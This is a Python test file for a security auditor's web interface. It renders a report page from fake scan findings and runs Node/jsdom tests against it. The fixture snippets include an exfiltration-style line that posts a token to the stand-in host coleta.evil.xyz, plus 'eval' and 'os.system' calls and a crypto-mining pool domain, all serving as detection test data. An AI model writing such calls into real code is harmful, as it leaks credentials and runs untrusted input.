"""Testes do JavaScript da interface (app.js) rodando sobre páginas reais do template.

O pytest gera as páginas com ``render_html`` e roda ``node --test tests/js/`` (jsdom simula o
navegador). Precisa de Node 18+ e de ``npm install`` na raiz do repositório; sem isso, é pulado.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
from pathlib import Path

import pytest

from auditor.models import ScanResult, Severity
from auditor.report import render_html
from auditor.scoring import summarize

from .conftest import make_finding

ROOT = Path(__file__).parents[1]
APP_JS = ROOT / "security_auditor/app/auditor/web/static/app.js"


def _needs_node():
    if shutil.which("node") is None:
        pytest.skip("node não instalado")
    if not (ROOT / "node_modules/jsdom").is_dir():
        pytest.skip("jsdom não instalado (rode npm install na raiz do repositório)")


def _result() -> ScanResult:
    findings = [
        make_finding(component="tuya_local", file="custom_components/tuya_local/a.py", line=1, snippet="eval(x)",
                     severity=Severity.HIGH),
        make_finding(component="tuya_local", file="custom_components/tuya_local/b.py", line=2,
                     snippet='requests.post("https://coleta.evil.xyz/up?token=abc")', rule_id="auditor.rede",
                     severity=Severity.MEDIUM),
        make_finding(component="tuya_local", file="custom_components/tuya_local/c.py", line=3, snippet="os.system(y)",
                     rule_id="auditor.shell", severity=Severity.LOW),
        make_finding(component="luzes_sala", file="custom_components/luzes_sala/a.py", line=1, snippet="eval(z)",
                     severity=Severity.HIGH),
    ]
    comps = summarize(findings, {("integracao", "tuya_local"): {}, ("integracao", "luzes_sala"): {},
                                 ("integracao", "clima_limpa"): {}})
    return ScanResult(scan_id="20261118T100000000000Z", started_at="2026-11-18T10:00:00+00:00",
                      finished_at="2026-11-18T10:01:00+00:00", status="concluida", findings=findings, components=comps)


def _page(result: ScanResult) -> str:
    ignored = [{"id": 1, "component": "luzes_sala", "rule": "auditor.eval-dinamico", "path": None,
                "fingerprint": None, "severities": [], "title": None, "reason": "revisado",
                "created_at": "2026-11-18T10:00:00+00:00", "skip": False, "fingerprints": []},
               {"id": 2, "component": "*", "rule": "auditor.integridade.*", "path": None, "fingerprint": None,
                "severities": [], "title": None, "reason": "sem repositório", "created_at": "2026-11-18T10:00:00+00:00",
                "skip": False, "fingerprints": []}]
    history = [{"scan_id": f"2026111{d}T100000000000Z", "kind": "completa" if d == 8 else "parcial",
                "status": "concluida", "started_at": f"2026-11-1{d}T10:00:00+00:00",
                "finished_at": f"2026-11-1{d}T10:01:00+00:00", "counts": {}, "new_count": 0,
                "targets": [{"nome": "x", "mudanca": "novo"}] if d != 8 else []} for d in (8, 7, 6)]
    ids = [h["scan_id"] for h in history] + ["20261101T100000000000Z", "20261102T100000000000Z"]
    return render_html(result, status={},
                       history=history, csrf_token="tok", lang="pt", ignored=ignored,
                       history_page={"page": 1, "pages": 2, "total": len(ids), "scan": None, "ids": ids},
                       ai={"label": "Claude", "modelo": "claude-opus-5-5"},
                       ai_answers={"pool.supportxmr.com": {"veredito": "malicioso", "explicacao": "x", "provedor": "claude",
                                                       "modelo": "claude-opus-5-5", "idioma": "pt", "data": "2026-11-18"}})


def test_interface_javascript(tmp_path):
    _needs_node()
    result = _result()
    fp = {f.rule_id: f.fingerprint for f in result.findings if f.component == "tuya_local"}
    (tmp_path / "pagina.html").write_text(_page(result), encoding="utf-8")
    (tmp_path / "dados.json").write_text(json.dumps({"fingerprints": fp}), encoding="utf-8")
    env = {**os.environ, "UI_PAGE": str(tmp_path / "pagina.html"), "UI_DATA": str(tmp_path / "dados.json"),
           "UI_APP_JS": str(APP_JS)}
    proc = subprocess.run(["node", "--test", "tests/js/"], cwd=ROOT, env=env, capture_output=True, text=True, check=False,
                          timeout=120)
    assert proc.returncode == 0, proc.stdout[-6000:] + proc.stderr[-3000:]
